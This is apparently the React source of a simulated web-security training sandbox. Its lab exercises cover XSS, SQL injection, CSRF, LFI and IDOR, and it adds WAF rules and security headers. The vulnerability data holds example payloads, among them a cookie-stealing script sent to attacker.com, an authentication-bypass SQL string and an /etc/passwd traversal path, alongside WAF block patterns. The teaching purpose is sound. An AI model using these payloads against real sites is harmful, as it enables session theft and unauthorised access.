import React, { useState, useEffect } from 'react';
import {
  Shield, AlertTriangle, CheckCircle2, XCircle, Activity,
  Code, Plus, Trash2, RefreshCw, Play, Eye, Lock,
  ShieldCheck, ShieldAlert, Globe, ChevronRight, Search, Zap
} from 'lucide-react';

interface Props {
  currentStepIndex: number;
  onVerifyStep: (action: string, inputs: Record<string, string>) => boolean;
  onStepSuccess: () => void;
  onWarning?: (msg: string) => void;
  checkProgressTrigger?: number | null;
}

type NavTab = 'intercept' | 'scanner' | 'waf' | 'headers';
type Severity = 'critical' | 'high' | 'medium' | 'low' | 'info';

interface Finding {
  id: string;
  type: string;
  severity: Severity;
  endpoint: string;
  description: string;
  payload: string;
  remediation: string;
  detected: boolean;
}

interface WafRule {
  id: string;
  name: string;
  type: 'xss' | 'sqli' | 'lfi' | 'rce' | 'custom';
  pattern: string;
  action: 'block' | 'log' | 'allow';
  enabled: boolean;
}

const SEV_BADGE: Record<Severity, string> = {
  critical: 'bg-red-100 text-red-700 border-red-200',
  high:     'bg-orange-100 text-orange-700 border-orange-200',
  medium:   'bg-amber-100 text-amber-700 border-amber-200',
  low:      'bg-blue-100 text-blue-700 border-blue-200',
  info:     'bg-zinc-100 text-zinc-500 border-zinc-200',
};

const VULNERABILITIES: Finding[] = [
  {
    id: 'xss1', type: 'Reflected XSS', severity: 'high', endpoint: 'GET /search?q=<payload>',
    description: 'User input from the "q" parameter is reflected directly into the HTML response without sanitisation, enabling script injection.',
    payload: '<script>document.location="https://attacker.com/steal?c="+document.cookie</script>',
    remediation: 'Encode all user-supplied output. Apply Content-Security-Policy headers. Use DOMPurify for client-side HTML.',
    detected: false,
  },
  {
    id: 'sqli1', type: 'SQL Injection', severity: 'critical', endpoint: "POST /login — username field",
    description: "The login form passes username directly into the SQL query without parameterisation. Authentication can be bypassed and data exfiltrated.",
    payload: "' OR '1'='1'; --",
    remediation: 'Use prepared statements with parameterised queries. Apply input validation and least-privilege DB accounts.',
    detected: false,
  },
  {
    id: 'csrf1', type: 'CSRF', severity: 'medium', endpoint: 'POST /user/update-email',
    description: 'No CSRF token is present on state-changing forms. An attacker can forge requests from a victim\'s browser.',
    payload: '<form action="https://target.com/user/update-email" method="POST"><input name="email" value="attacker@evil.com" /></form>',
    remediation: 'Implement synchronised CSRF tokens on all state-changing forms. Validate the Origin and Referer headers.',
    detected: false,
  },
  {
    id: 'lfi1', type: 'Local File Inclusion', severity: 'high', endpoint: 'GET /page?file=<payload>',
    description: 'The file parameter is not validated, allowing an attacker to read arbitrary files from the server filesystem.',
    payload: '../../../../etc/passwd',
    remediation: 'Whitelist allowed file paths. Never pass user input to filesystem operations directly.',
    detected: false,
  },
  {
    id: 'idor1', type: 'Insecure Direct Object Reference', severity: 'medium', endpoint: 'GET /api/orders/<id>',
    description: 'Order IDs are sequential integers with no access control check. Any authenticated user can view other users\' orders.',
    payload: '/api/orders/1001, /api/orders/1002 (unauthorized)',
    remediation: 'Enforce object-level authorisation on every API endpoint. Use UUIDs instead of sequential IDs.',
    detected: false,
  },
];

const DEFAULT_WAF_RULES: WafRule[] = [
  { id: 'w1', name: 'SQL Injection Basic',    type: 'sqli',   pattern: "UNION|SELECT|INSERT|DROP|--",   action: 'block', enabled: true },
  { id: 'w2', name: 'Script Tag Block',        type: 'xss',    pattern: "<script[^>]*>",                  action: 'block', enabled: true },
  { id: 'w3', name: 'Path Traversal',          type: 'lfi',    pattern: "\\.\\./|\\.\\.\\\\/",            action: 'block', enabled: false },
];

const SECURITY_HEADERS: { name: string; value: string; description: string; applied: boolean }[] = [
  { name: 'Content-Security-Policy', value: "default-src 'self'; script-src 'self'", description: 'Prevents XSS by restricting resource origins', applied: false },
  { name: 'X-Content-Type-Options',  value: 'nosniff',                               description: 'Prevents MIME-type sniffing attacks',          applied: false },
  { name: 'X-Frame-Options',         value: 'DENY',                                  description: 'Prevents clickjacking via iframe embedding',   applied: false },
  { name: 'Strict-Transport-Security', value: 'max-age=31536000; includeSubDomains', description: 'Enforces HTTPS for all connections',           applied: false },
  { name: 'Referrer-Policy',         value: 'strict-origin-when-cross-origin',       description: 'Controls how much referrer info is sent',      applied: false },
];

const HTTP_REQUEST_TEMPLATE = `GET /search?q=hello HTTP/1.1
Host: vulnerable-app.local
User-Agent: Mozilla/5.0 (X11; Linux x86_64)
Accept: text/html,application/xhtml+xml
Cookie: session=abc123def456
Connection: keep-alive`;

export function CybersecWebSandbox({ currentStepIndex, onVerifyStep, onStepSuccess, onWarning, checkProgressTrigger }: Props) {
  const [tab, setTab] = useState<NavTab>('scanner');
  const [showWarningBanner, setShowWarningBanner] = useState(false);

  useEffect(() => {
    if (checkProgressTrigger && checkProgressTrigger > 0) {
      setShowWarningBanner(true);
      setTimeout(() => setShowWarningBanner(false), 5000);
      onWarning?.('You have uncompleted tasks! Please attempt and complete the sandbox tasks before checking progress.');
    }
  }, [checkProgressTrigger]);

  const [status, setStatus] = useState<{ type: 'success' | 'error' | 'info'; text: string }>({ type: 'info', text: 'Web Security Workstation ready. Select a vulnerability to test.' });
  const [findings, setFindings] = useState<Finding[]>(VULNERABILITIES);
  const [wafRules, setWafRules] = useState<WafRule[]>(DEFAULT_WAF_RULES);
  const [headers, setHeaders] = useState(SECURITY_HEADERS);
  const [httpRequest, setHttpRequest] = useState(HTTP_REQUEST_TEMPLATE);
  const [httpResponse, setHttpResponse] = useState('');
  const [intercepting, setIntercepting] = useState(false);
  const [selectedFinding, setSelectedFinding] = useState<string | null>(null);
  const [scanning, setScanning] = useState(false);
  const [scanProgress, setScanProgress] = useState(0);
  const [scanLog, setScanLog] = useState<string[]>([]);
  const [wafForm, setWafForm] = useState({ name: '', type: 'xss' as WafRule['type'], pattern: '', action: 'block' as 'block'|'log'|'allow' });
  const [xssDetected, setXssDetected] = useState(false);
  const [sqliDetected, setSqliDetected] = useState(false);
  const [csrfTested, setCsrfTested] = useState(false);
  const [wafXssAdded, setWafXssAdded] = useState(false);
  const [wafSqliAdded, setWafSqliAdded] = useState(false);
  const [headersApplied, setHeadersApplied] = useState(0);

  useEffect(() => {
    if (currentStepIndex === 0) setTab('scanner');
    else if (currentStepIndex === 1) setTab('scanner');
    else if (currentStepIndex === 2) setTab('intercept');
    else if (currentStepIndex === 3) setTab('waf');
    else if (currentStepIndex === 4) setTab('waf');
    else if (currentStepIndex === 5) setTab('headers');
  }, [currentStepIndex]);

  const flash = (type: 'success' | 'error' | 'info', text: string) => setStatus({ type, text });

  const testVulnerability = (id: string) => {
    const f = findings.find(x => x.id === id);
    if (!f) return;
    setSelectedFinding(id);
    setFindings(prev => prev.map(x => x.id === id ? {...x, detected: true} : x));

    if (id === 'xss1') {
      setXssDetected(true);
      setHttpResponse(`HTTP/1.1 200 OK\nContent-Type: text/html\n\n<html><body>\n<h1>Search Results for: ${f.payload}</h1>\n<!-- ⚠️  XSS PAYLOAD REFLECTED UNESCAPED -->\n</body></html>`);
      flash('success', '⚠ XSS vulnerability confirmed. Payload reflected in response body.');
      const ok = onVerifyStep('xss_detect', { endpoint: f.endpoint });
      if (ok) onStepSuccess();
    } else if (id === 'sqli1') {
      setSqliDetected(true);
      setHttpResponse(`HTTP/1.1 200 OK\nContent-Type: application/json\n\n{"status":"logged_in","user":"admin","role":"superuser"}\n\n-- ⚠️  SQL INJECTION: Authentication bypassed\n-- Query: SELECT * FROM users WHERE username='' OR '1'='1'; --'`);
      flash('success', '⚠ SQL Injection confirmed. Authentication bypassed — admin session granted.');
      const ok = onVerifyStep('sqli_detect', { endpoint: f.endpoint });
      if (ok) onStepSuccess();
    } else if (id === 'csrf1') {
      setCsrfTested(true);
      setHttpResponse(`HTTP/1.1 200 OK\nContent-Type: application/json\n\n{"status":"email_updated","new_email":"attacker@evil.com"}\n\n-- ⚠️  CSRF: No token validated — request was accepted`);
      flash('success', '⚠ CSRF confirmed. Forged request accepted — email changed without user consent.');
      const ok = onVerifyStep('csrf_test', { endpoint: f.endpoint });
      if (ok) onStepSuccess();
    } else {
      setHttpResponse(`HTTP/1.1 200 OK\nContent-Type: text/plain\n\n[VULNERABILITY CONFIRMED]\nType: ${f.type}\nEndpoint: ${f.endpoint}\nPayload executed successfully.`);
      flash('info', `Vulnerability ${f.type} tested and confirmed.`);
    }
  };

  const runFullScan = () => {
    if (scanning) return;
    setScanning(true);
    setScanProgress(0);
    setScanLog([]);
    const logs = [
      'Initialising OWASP ZAP scan against http://vulnerable-app.local',
      'Crawling application... 23 unique URLs found',
      'Testing for SQL Injection on 8 parameters...',
      '[HIGH] SQL Injection confirmed on POST /login (username)',
      'Testing for Cross-Site Scripting on 12 parameters...',
      '[HIGH] Reflected XSS on GET /search (q parameter)',
      'Testing for CSRF on 6 forms...',
      '[MEDIUM] CSRF token missing on POST /user/update-email',
      'Testing for Local File Inclusion...',
      '[HIGH] LFI confirmed on GET /page (file parameter)',
      'Testing for IDOR on 4 endpoints...',
      '[MEDIUM] IDOR on GET /api/orders/{id}',
      'Scan complete: 1 Critical · 2 High · 2 Medium',
    ];
    let i = 0;
    const interval = setInterval(() => {
      i++;
      setScanProgress(Math.round((i / logs.length) * 100));
      setScanLog(prev => [...prev, logs[i - 1]]);
      if (i >= logs.length) {
        clearInterval(interval);
        setScanning(false);
        setFindings(prev => prev.map(f => ({...f, detected: true})));
        flash('success', `Scan complete. 5 vulnerabilities found: 1 Critical · 2 High · 2 Medium`);
        setXssDetected(true); setSqliDetected(true);
      }
    }, 450);
  };

  const sendInterceptedRequest = () => {
    setIntercepting(true);
    setTimeout(() => {
      setHttpResponse(`HTTP/1.1 200 OK\nContent-Type: text/html\nX-Powered-By: PHP/7.4.3\nServer: Apache/2.4.52\n\n<html><body>Response received. No CSRF token found in request.</body></html>`);
      setIntercepting(false);
      flash('info', 'Request forwarded. Check the response for missing CSRF tokens or information disclosure headers.');
    }, 800);
  };

  const addWafRule = () => {
    if (!wafForm.name.trim() || !wafForm.pattern.trim()) { flash('error', 'Name and pattern are required.'); return; }
    const rule: WafRule = { id: `w${Date.now()}`, ...wafForm, enabled: true };
    setWafRules(prev => [...prev, rule]);
    setWafForm({ name: '', type: 'xss', pattern: '', action: 'block' });
    if (rule.type === 'xss') setWafXssAdded(true);
    if (rule.type === 'sqli') setWafSqliAdded(true);
    flash('success', `WAF rule '${rule.name}' added and active.`);
    const step = currentStepIndex === 3 ? 'waf_rule_xss' : 'waf_rule_sqli';
    const ok = onVerifyStep(step, { name: rule.name, type: rule.type });
    if (ok) onStepSuccess();
  };

  const applyHeader = (name: string) => {
    setHeaders(prev => prev.map(h => h.name === name ? {...h, applied: true} : h));
    const newCount = headers.filter(h => h.applied).length + 1;
    setHeadersApplied(newCount);
    flash('success', `${name} header applied to all responses.`);
    if (newCount >= 3) {
      const ok = onVerifyStep('security_headers', { count: String(newCount) });
      if (ok) onStepSuccess();
    }
  };

  const detectedCount = findings.filter(f => f.detected).length;
  const selected = findings.find(f => f.id === selectedFinding);

  return (
    <div className="border border-zinc-200 bg-[#f4f5f6] rounded-2xl overflow-hidden text-zinc-800 flex flex-col h-full font-mono text-sm shadow-xl">
      {showWarningBanner && (
        <div className="bg-amber-50 border-b-2 border-amber-500 px-4 py-2.5 flex items-center gap-2.5 shrink-0 font-sans">
          <AlertTriangle className="w-4 h-4 text-amber-600 shrink-0" />
          <span className="text-xs font-bold text-amber-900">
            ⚠️ WARNING: You have uncompleted tasks. Please attempt the task first.
          </span>
        </div>
      )}
      {/* Header */}
      <div className="flex items-center justify-between px-4 py-2.5 bg-[#1e2433] text-white border-b border-zinc-700">
        <div className="flex items-center gap-2">
          <Globe className="w-4 h-4 text-orange-400" />
          <span className="text-sm font-semibold tracking-wide">Web Application Security Workstation</span>
          <span className="ml-2 text-[10px] text-zinc-400 bg-zinc-700 px-2 py-0.5 rounded-full">TARGET: vulnerable-app.local</span>
        </div>
        <div className="flex items-center gap-3 text-xs">
          <span className="text-zinc-400">OWASP ZAP 2.14</span>
          <span className="flex items-center gap-1 text-orange-400"><span className="w-1.5 h-1.5 bg-orange-400 rounded-full" />{detectedCount}/5 found</span>
        </div>
      </div>

      {/* Status Bar */}
      <div className={`px-4 py-2 text-xs flex items-center gap-2 border-b border-zinc-200 font-sans ${
        status.type === 'success' ? 'bg-emerald-50 text-emerald-700' :
        status.type === 'error'   ? 'bg-red-50 text-red-700' :
                                    'bg-orange-50 text-orange-700'
      }`}>
        {status.type === 'success' ? <CheckCircle2 className="w-3.5 h-3.5 shrink-0" /> :
         status.type === 'error'   ? <XCircle className="w-3.5 h-3.5 shrink-0" /> :
                                     <ShieldAlert className="w-3.5 h-3.5 shrink-0" />}
        {status.text}
      </div>

      {/* Nav Tabs */}
      <div className="flex border-b border-zinc-200 bg-white text-xs font-sans">
        {([
          { id: 'intercept', label: 'Proxy/Intercept', icon: <Eye className="w-3.5 h-3.5" /> },
          { id: 'scanner',   label: 'Scanner',         icon: <Search className="w-3.5 h-3.5" /> },
          { id: 'waf',       label: 'WAF Rules',        icon: <Shield className="w-3.5 h-3.5" /> },
          { id: 'headers',   label: 'Sec Headers',      icon: <Lock className="w-3.5 h-3.5" /> },
        ] as { id: NavTab; label: string; icon: React.ReactNode }[]).map(t => (
          <button key={t.id} onClick={() => setTab(t.id)}
            className={`flex items-center gap-1.5 px-4 py-2.5 border-b-2 transition-colors cursor-pointer ${
              tab === t.id ? 'border-orange-500 text-orange-600 bg-orange-50' : 'border-transparent text-zinc-500 hover:text-zinc-700 hover:bg-zinc-50'
            }`}>
            {t.icon}{t.label}
          </button>
        ))}
      </div>

      <div className="flex-1 overflow-y-auto p-4 space-y-4 font-sans">

        {/* PROXY / INTERCEPT */}
        {tab === 'intercept' && (
          <div className="grid grid-cols-2 gap-4">
            <div className="bg-white border border-zinc-200 rounded-lg p-4">
              <div className="flex items-center justify-between mb-3">
                <h3 className="text-xs font-semibold text-zinc-700 flex items-center gap-1.5"><Code className="w-3.5 h-3.5" />HTTP Request</h3>
                <button onClick={sendInterceptedRequest} disabled={intercepting}
                  className="flex items-center gap-1 px-3 py-1.5 rounded-md bg-orange-500 hover:bg-orange-600 text-white text-xs font-semibold cursor-pointer disabled:opacity-50 transition-colors">
                  {intercepting ? <RefreshCw className="w-3 h-3 animate-spin" /> : <Play className="w-3 h-3" />} Send
                </button>
              </div>
              <textarea value={httpRequest} onChange={e => setHttpRequest(e.target.value)} rows={12}
                className="w-full bg-[#1a1a2e] text-emerald-300 font-mono text-[11px] p-3 rounded-md resize-none focus:outline-none leading-relaxed border border-zinc-700" />
            </div>
            <div className="bg-white border border-zinc-200 rounded-lg p-4">
              <h3 className="text-xs font-semibold text-zinc-700 mb-3 flex items-center gap-1.5"><Eye className="w-3.5 h-3.5" />HTTP Response</h3>
              <div className="bg-[#1a1a2e] text-zinc-300 font-mono text-[11px] p-3 rounded-md h-48 overflow-y-auto leading-relaxed border border-zinc-700">
                {httpResponse ? httpResponse.split('\n').map((l, i) => (
                  <div key={i} className={l.includes('⚠') || l.includes('[VULN') ? 'text-red-400' : l.startsWith('HTTP') ? 'text-emerald-400' : ''}>{l}</div>
                )) : <span className="text-zinc-500">Response will appear here after sending a request.</span>}
              </div>
              <div className="mt-3 p-3 bg-amber-50 border border-amber-200 rounded-md text-xs text-amber-700">
                <strong>Analyst Note:</strong> Inspect response headers for information disclosure (Server, X-Powered-By) and ensure CSRF tokens are present in state-changing forms.
              </div>
            </div>
          </div>
        )}

        {/* SCANNER */}
        {tab === 'scanner' && (
          <div className="space-y-4">
            <div className="bg-white border border-zinc-200 rounded-lg p-4">
              <div className="flex items-center justify-between mb-3">
                <h3 className="text-sm font-semibold text-zinc-700 flex items-center gap-2"><Zap className="w-4 h-4 text-orange-500" />Active Vulnerability Scanner</h3>
                <button onClick={runFullScan} disabled={scanning}
                  className="flex items-center gap-1.5 px-4 py-2 rounded-md bg-orange-500 hover:bg-orange-600 text-white text-xs font-semibold cursor-pointer disabled:opacity-50 transition-colors">
                  {scanning ? <><RefreshCw className="w-3 h-3 animate-spin" /> Scanning…</> : <><Play className="w-3 h-3" /> Run Full Scan</>}
                </button>
              </div>
              {scanning && (
                <div className="mb-4">
                  <div className="flex justify-between text-xs text-zinc-500 mb-1"><span>Scanning vulnerable-app.local...</span><span>{scanProgress}%</span></div>
                  <div className="w-full bg-zinc-200 rounded-full h-1.5"><div className="bg-orange-500 h-1.5 rounded-full transition-all" style={{ width: `${scanProgress}%` }} /></div>
                </div>
              )}
              {scanLog.length > 0 && (
                <div className="bg-[#1a1a2e] p-3 rounded-md mb-4 text-[11px] font-mono max-h-32 overflow-y-auto">
                  {scanLog.map((l, i) => <div key={i} className={l.includes('CRITICAL') || l.includes('HIGH') ? 'text-red-400' : l.includes('MEDIUM') ? 'text-amber-400' : l.includes('complete') ? 'text-emerald-400' : 'text-zinc-300'}>{l}</div>)}
                </div>
              )}
            </div>

            <div className="grid grid-cols-3 gap-3">
              {findings.map(f => (
                <div key={f.id} onClick={() => setSelectedFinding(selectedFinding === f.id ? null : f.id)}
                  className={`bg-white border rounded-lg p-3 cursor-pointer transition-all ${selectedFinding === f.id ? 'border-orange-400 ring-1 ring-orange-200' : 'border-zinc-200 hover:border-zinc-300'}`}>
                  <div className="flex items-center justify-between mb-2">
                    <span className={`px-1.5 py-0.5 rounded border text-[10px] font-bold ${SEV_BADGE[f.severity]}`}>{f.severity}</span>
                    {f.detected && <CheckCircle2 className="w-3.5 h-3.5 text-emerald-500" />}
                  </div>
                  <div className="text-xs font-semibold text-zinc-800 mb-1">{f.type}</div>
                  <div className="text-[10px] text-zinc-500 font-mono truncate">{f.endpoint}</div>
                  <button onClick={e => { e.stopPropagation(); testVulnerability(f.id); }}
                    className="mt-2 w-full flex items-center justify-center gap-1 px-2 py-1 rounded border border-orange-300 text-orange-600 text-[10px] font-semibold hover:bg-orange-50 cursor-pointer transition-colors">
                    <Play className="w-2.5 h-2.5" /> Test
                  </button>
                </div>
              ))}
            </div>

            {selected && (
              <div className="bg-white border border-orange-200 rounded-lg p-4 text-xs space-y-3">
                <div className="flex items-center gap-2">
                  <span className={`px-2 py-0.5 rounded border font-bold ${SEV_BADGE[selected.severity]}`}>{selected.severity.toUpperCase()}</span>
                  <span className="font-semibold text-zinc-800">{selected.type}</span>
                </div>
                <div><span className="font-medium text-zinc-500">Endpoint:</span> <code className="font-mono text-zinc-700">{selected.endpoint}</code></div>
                <div><span className="font-medium text-zinc-500">Description:</span> <span className="text-zinc-600">{selected.description}</span></div>
                <div><span className="font-medium text-zinc-500">Payload Used:</span>
                  <code className="block mt-1 bg-[#1a1a2e] text-red-300 p-2 rounded font-mono text-[10px] break-all">{selected.payload}</code>
                </div>
                <div className="bg-emerald-50 border border-emerald-200 rounded p-2 text-emerald-700">
                  <span className="font-semibold">Remediation: </span>{selected.remediation}
                </div>
              </div>
            )}
          </div>
        )}

        {/* WAF RULES */}
        {tab === 'waf' && (
          <div className="space-y-4">
            <div className="bg-white border border-zinc-200 rounded-lg p-4">
              <h3 className="text-sm font-semibold text-zinc-700 mb-3 flex items-center gap-2"><Shield className="w-4 h-4 text-orange-500" />Add WAF Rule</h3>
              <div className="grid grid-cols-4 gap-3 mb-3 text-xs">
                <div>
                  <label className="text-zinc-500 font-medium mb-1 block">Rule Name</label>
                  <input value={wafForm.name} onChange={e => setWafForm(f => ({...f, name: e.target.value}))} placeholder="e.g. Block XSS Event Handlers"
                    className="w-full border border-zinc-300 rounded-md px-2.5 py-1.5 focus:outline-none focus:border-orange-400" />
                </div>
                <div>
                  <label className="text-zinc-500 font-medium mb-1 block">Type</label>
                  <select value={wafForm.type} onChange={e => setWafForm(f => ({...f, type: e.target.value as WafRule['type']}))}
                    className="w-full border border-zinc-300 rounded-md px-2.5 py-1.5 bg-white focus:outline-none focus:border-orange-400 cursor-pointer">
                    <option value="xss">XSS</option><option value="sqli">SQL Injection</option><option value="lfi">LFI</option><option value="rce">RCE</option><option value="custom">Custom</option>
                  </select>
                </div>
                <div>
                  <label className="text-zinc-500 font-medium mb-1 block">Pattern (Regex)</label>
                  <input value={wafForm.pattern} onChange={e => setWafForm(f => ({...f, pattern: e.target.value}))} placeholder='e.g. on\w+\s*='
                    className="w-full border border-zinc-300 rounded-md px-2.5 py-1.5 font-mono focus:outline-none focus:border-orange-400" />
                </div>
                <div>
                  <label className="text-zinc-500 font-medium mb-1 block">Action</label>
                  <select value={wafForm.action} onChange={e => setWafForm(f => ({...f, action: e.target.value as 'block'|'log'|'allow'}))}
                    className="w-full border border-zinc-300 rounded-md px-2.5 py-1.5 bg-white focus:outline-none focus:border-orange-400 cursor-pointer">
                    <option value="block">Block (403)</option><option value="log">Log Only</option><option value="allow">Allow</option>
                  </select>
                </div>
              </div>
              <button onClick={addWafRule}
                className="flex items-center gap-1.5 px-4 py-2 rounded-md bg-orange-500 hover:bg-orange-600 text-white text-xs font-semibold cursor-pointer transition-colors">
                <Plus className="w-3.5 h-3.5" /> Add Rule
              </button>
            </div>

            <div className="bg-white border border-zinc-200 rounded-lg overflow-hidden">
              <div className="flex items-center gap-2 px-4 py-2 bg-zinc-50 border-b border-zinc-200">
                <ShieldCheck className="w-3.5 h-3.5 text-zinc-500" />
                <span className="text-xs font-semibold text-zinc-600">Active WAF Rules ({wafRules.length})</span>
              </div>
              <table className="w-full text-xs">
                <thead><tr className="text-zinc-400 border-b border-zinc-100 text-[10px] bg-zinc-50">
                  <th className="px-3 py-1.5 text-left">Name</th><th className="px-3 py-1.5 text-left">Type</th><th className="px-3 py-1.5 text-left">Pattern</th><th className="px-3 py-1.5 text-left">Action</th><th className="px-3 py-1.5 text-left">Status</th>
                </tr></thead>
                <tbody>
                  {wafRules.map(r => (
                    <tr key={r.id} className="border-b border-zinc-50 hover:bg-zinc-50">
                      <td className="px-3 py-2 font-medium text-zinc-700">{r.name}</td>
                      <td className="px-3 py-2"><span className="uppercase text-[10px] text-zinc-500 font-mono">{r.type}</span></td>
                      <td className="px-3 py-2 font-mono text-[10px] text-zinc-500 max-w-[150px] truncate">{r.pattern}</td>
                      <td className="px-3 py-2">
                        <span className={`px-1.5 py-0.5 rounded border text-[10px] font-medium ${r.action === 'block' ? 'bg-red-50 text-red-700 border-red-200' : r.action === 'log' ? 'bg-amber-50 text-amber-700 border-amber-200' : 'bg-emerald-50 text-emerald-700 border-emerald-200'}`}>{r.action}</span>
                      </td>
                      <td className="px-3 py-2">
                        <button onClick={() => setWafRules(prev => prev.map(x => x.id === r.id ? {...x, enabled: !x.enabled} : x))}
                          className={`px-2 py-0.5 rounded text-[10px] font-medium cursor-pointer border transition-colors ${r.enabled ? 'bg-emerald-50 text-emerald-700 border-emerald-200 hover:bg-emerald-100' : 'bg-zinc-100 text-zinc-400 border-zinc-200'}`}>
                          {r.enabled ? 'Active' : 'Inactive'}
                        </button>
                      </td>
                    </tr>
                  ))}
                </tbody>
              </table>
            </div>
          </div>
        )}

        {/* SECURITY HEADERS */}
        {tab === 'headers' && (
          <div className="space-y-4">
            <div className="bg-white border border-zinc-200 rounded-lg p-4">
              <div className="flex items-center justify-between mb-4">
                <h3 className="text-sm font-semibold text-zinc-700 flex items-center gap-2"><Lock className="w-4 h-4 text-orange-500" />HTTP Security Headers</h3>
                <span className="text-xs text-zinc-500">{headers.filter(h => h.applied).length}/{headers.length} applied</span>
              </div>
              <div className="space-y-3">
                {headers.map(h => (
                  <div key={h.name} className={`border rounded-lg p-3 transition-colors ${h.applied ? 'bg-emerald-50 border-emerald-200' : 'bg-white border-zinc-200 hover:border-zinc-300'}`}>
                    <div className="flex items-center justify-between">
                      <div className="flex-1">
                        <div className="flex items-center gap-2 mb-1">
                          <code className="text-xs font-mono font-semibold text-zinc-800">{h.name}</code>
                          {h.applied && <CheckCircle2 className="w-3.5 h-3.5 text-emerald-500" />}
                        </div>
                        <code className="text-[10px] font-mono text-zinc-500">{h.value}</code>
                        <p className="text-[10px] text-zinc-400 mt-1">{h.description}</p>
                      </div>
                      <button onClick={() => applyHeader(h.name)} disabled={h.applied}
                        className="ml-3 shrink-0 px-3 py-1.5 rounded-md text-xs font-semibold cursor-pointer disabled:opacity-50 disabled:cursor-not-allowed transition-colors bg-orange-500 hover:bg-orange-600 text-white">
                        {h.applied ? 'Applied' : 'Apply'}
                      </button>
                    </div>
                  </div>
                ))}
              </div>
              {headers.filter(h => h.applied).length >= 3 && (
                <div className="mt-4 flex items-center gap-2 text-emerald-700 bg-emerald-50 border border-emerald-200 rounded-lg p-3 text-xs">
                  <ShieldCheck className="w-4 h-4 shrink-0" />
                  Security headers applied. HTTP response hardening is complete.
                </div>
              )}
            </div>
          </div>
        )}
      </div>
    </div>
  );
}
